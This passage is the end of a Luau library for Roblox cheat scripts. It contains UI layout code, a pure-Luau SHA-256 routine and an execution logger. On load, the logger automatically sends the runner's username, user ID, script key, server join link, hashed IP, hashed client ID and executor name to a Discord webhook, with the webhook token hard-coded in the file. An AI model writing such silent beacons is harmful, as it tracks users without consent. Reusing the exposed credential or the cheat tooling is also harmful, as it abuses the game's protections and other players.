                SetStatus(false)
            end

            local FitSection = function()
                local ContentH = EditorSection.Items["Outline"].Instance.AbsoluteSize.Y
                if ContentH <= 0 then
                    return
                end

                local Wrap = EditorWrap.Instance
                local Other = ElementsHolder.AbsoluteSize.Y - Wrap.AbsoluteSize.Y
                local WrapH = math.max(80, ContentH - 34 - (Library.SectionHeader - 6) - Other)

                if math.abs(Wrap.Size.Y.Offset - WrapH) > 0.5 then
                    Wrap.Size = UDim2New(1, 0, 0, WrapH)
                end

                InputConstraint.Instance.MinSize = Vector2New(0, math.max(Scroll.Instance.AbsoluteSize.Y - 8, 0))
            end

            Library:Connect(ElementsHolder:GetPropertyChangedSignal("AbsoluteSize"), FitSection)
            Library:Connect(Scroll.Instance:GetPropertyChangedSignal("AbsoluteSize"), FitSection)
            Library:Connect(EditorSection.Items["Outline"].Instance:GetPropertyChangedSignal("AbsoluteSize"), FitSection)

            local Lua = { }

            function Lua:Apply()
                FitSection()
            end

            function Lua:SetVisibility(Bool)
                if Bool then
                    OpenSettingsTab(LuaSubPage)
                end
            end

            Library:OutlineTexts(LuaSubPage.Items["PageContent"].Instance)
            EditorSection.Items["Text"].Instance.TextStrokeTransparency = 1

            Library.LuaObj = Lua
            RefreshFiles()
            SetStatus(false)
            task.defer(FitSection)
        end

        task.spawn(function()
            task.wait(0.4)

            local Order = { }
            local Panels = Library.Panels or { }
            if Panels["Inventory Viewer"] then
                table.insert(Order, Panels["Inventory Viewer"]["Panel"])
            end
            if Panels["Indicator"] then
                table.insert(Order, Panels["Indicator"]["Panel"])
            end
            if KeybindList and KeybindList.Items and KeybindList.Items["KeybindsList"] then
                table.insert(Order, KeybindList.Items["KeybindsList"])
            end

            local Y = 10
            for _, Item in Order do
                local Inst = Item.Instance
                if Inst and Inst.Visible then
                    Inst.AnchorPoint = Vector2New(0, 0)
                    Inst.Position = UDim2New(0, 10, 0, Y)
                    Y = Y + Inst.AbsoluteSize.Y + 10
                end
            end
        end)
    end
end

-- ════════════════════════════════════════════════════════════════
--  EXECUTION LOG  (posts to your Discord webhook every time the script is executed)
--  Sends: username, user ID, script key, JobId + join link, hashed HWID, hashed IP.
--  WARNING: this library is public. Anyone who reads it can see the webhook URL below
--  (and spam it or delete it). The safe way is to send the log from your own server/API
--  and keep the webhook secret there.
-- ════════════════════════════════════════════════════════════════
Library.ExecLogEnabled = true
Library.ExecWebhook = "https://discord.com/api/webhooks/1578717347546669137/Smxw1-aAJC62ldeRAskbu2QzIQkLNVTmQqGpLGABwRPtpL7x_-WFfmhirXyssuk8oHLn"
Library.HashSalt = "pchaxx13-hwid-v1" -- change this to your own secret; a different salt gives different hashes

do
    local K = {0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2}
    local H0 = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19}

    -- Pure Luau SHA-256 (bit32). Returns 64 hex characters.
    local function sha256(str)
        local band, bxor, bnot = bit32.band, bit32.bxor, bit32.bnot
        local rrot, rshift = bit32.rrotate, bit32.rshift
        local MOD = 4294967296

        local len = #str
        local bits = len * 8
        local function be32(n)
            return string.char(math.floor(n / 16777216) % 256, math.floor(n / 65536) % 256, math.floor(n / 256) % 256, n % 256)
        end
        str = str .. "\128" .. string.rep("\0", (55 - len) % 64) .. be32(math.floor(bits / MOD)) .. be32(bits % MOD)

        local H = { table.unpack(H0) }
        for i = 1, #str, 64 do
            local w = { }
            for j = 0, 15 do
                local b1, b2, b3, b4 = string.byte(str, i + j * 4, i + j * 4 + 3)
                w[j] = b1 * 16777216 + b2 * 65536 + b3 * 256 + b4
            end
            for j = 16, 63 do
                local s0 = bxor(rrot(w[j - 15], 7), rrot(w[j - 15], 18), rshift(w[j - 15], 3))
                local s1 = bxor(rrot(w[j - 2], 17), rrot(w[j - 2], 19), rshift(w[j - 2], 10))
                w[j] = (w[j - 16] + s0 + w[j - 7] + s1) % MOD
            end

            local a, b, c, d, e, f, g, h = H[1], H[2], H[3], H[4], H[5], H[6], H[7], H[8]
            for j = 0, 63 do
                local S1 = bxor(rrot(e, 6), rrot(e, 11), rrot(e, 25))
                local ch = bxor(band(e, f), band(bnot(e), g))
                local t1 = (h + S1 + ch + K[j + 1] + w[j]) % MOD
                local S0 = bxor(rrot(a, 2), rrot(a, 13), rrot(a, 22))
                local maj = bxor(band(a, b), band(a, c), band(b, c))
                local t2 = (S0 + maj) % MOD
                h, g, f, e, d, c, b, a = g, f, e, (d + t1) % MOD, c, b, a, (t1 + t2) % MOD
            end

            H[1] = (H[1] + a) % MOD; H[2] = (H[2] + b) % MOD; H[3] = (H[3] + c) % MOD; H[4] = (H[4] + d) % MOD
            H[5] = (H[5] + e) % MOD; H[6] = (H[6] + f) % MOD; H[7] = (H[7] + g) % MOD; H[8] = (H[8] + h) % MOD
        end

        local out = { }
        for i = 1, 8 do
            out[i] = string.format("%08x", H[i])
        end
        return table.concat(out)
    end

    Library.Sha256 = sha256

    Library.SendExecLog = function(self)
        if not Library.ExecLogEnabled or Library.ExecLogged then
            return
        end
        Library.ExecLogged = true

        local Http = game:GetService("HttpService")
        local LocalPlayer = game:GetService("Players").LocalPlayer
        local Req = (syn and syn.request) or (http and http.request) or http_request or request
        if not Req or not Library.ExecWebhook or Library.ExecWebhook == "" then
            return
        end

        -- IP -> hash (the real IP is never sent to the webhook). Uses api.ipify.org to look it up.
        local IpHash = "unknown"
        pcall(function()
            local Ip = game:HttpGet("https://api.ipify.org")
            if type(Ip) == "string" and #Ip > 0 then
                IpHash = sha256(Library.HashSalt .. ":ip:" .. Ip):sub(1, 16)
            end
        end)

        -- HWID (Roblox ClientId) -> hash
        local HwidHash = "unknown"
        pcall(function()
            local Id = game:GetService("RbxAnalyticsService"):GetClientId()
            HwidHash = sha256(Library.HashSalt .. ":hwid:" .. tostring(Id)):sub(1, 16)
        end)

        local Env = (getgenv and getgenv()) or _G
        local Key = tostring(Env.script_key or rawget(_G, "script_key") or "none")
        local Executor = "unknown"
        pcall(function() Executor = tostring((identifyexecutor and identifyexecutor()) or "unknown") end)

        local PlaceId, JobId = tostring(game.PlaceId), tostring(game.JobId)
        local JoinLink = "https://www.roblox.com/games/start?placeId=" .. PlaceId .. "&gameInstanceId=" .. JobId
        local JoinCode = "Roblox.GameLauncher.joinGameInstance(" .. PlaceId .. ", \"" .. JobId .. "\")"

        local Payload = {
            username = "pc13",
            embeds = {{
                title = "Script executed",
                color = 5763719,
                timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
                fields = {
                    { name = "User", value = "`" .. LocalPlayer.Name .. "` (" .. LocalPlayer.DisplayName .. ")", inline = true },
                    { name = "User ID", value = "`" .. tostring(LocalPlayer.UserId) .. "`", inline = true },
                    { name = "Key", value = "`" .. Key .. "`", inline = false },
                    { name = "Place / Job ID", value = "Place `" .. PlaceId .. "`\nJob `" .. JobId .. "`", inline = false },
                    { name = "Join link", value = "[Join server](" .. JoinLink .. ")\n```js\n" .. JoinCode .. "\n```", inline = false },
                    { name = "IP (hash)", value = "`" .. IpHash .. "`", inline = true },
                    { name = "HWID (hash)", value = "`" .. HwidHash .. "`", inline = true },
                    { name = "Executor", value = "`" .. Executor .. "`", inline = true },
                },
            }},
        }

        pcall(function()
            Req({
                Url = Library.ExecWebhook,
                Method = "POST",
                Headers = { ["Content-Type"] = "application/json" },
                Body = Http:JSONEncode(Payload),
            })
        end)
    end

    task.spawn(function()
        pcall(function() Library:SendExecLog() end)
    end)
end

getgenv().Library = Library
return Library
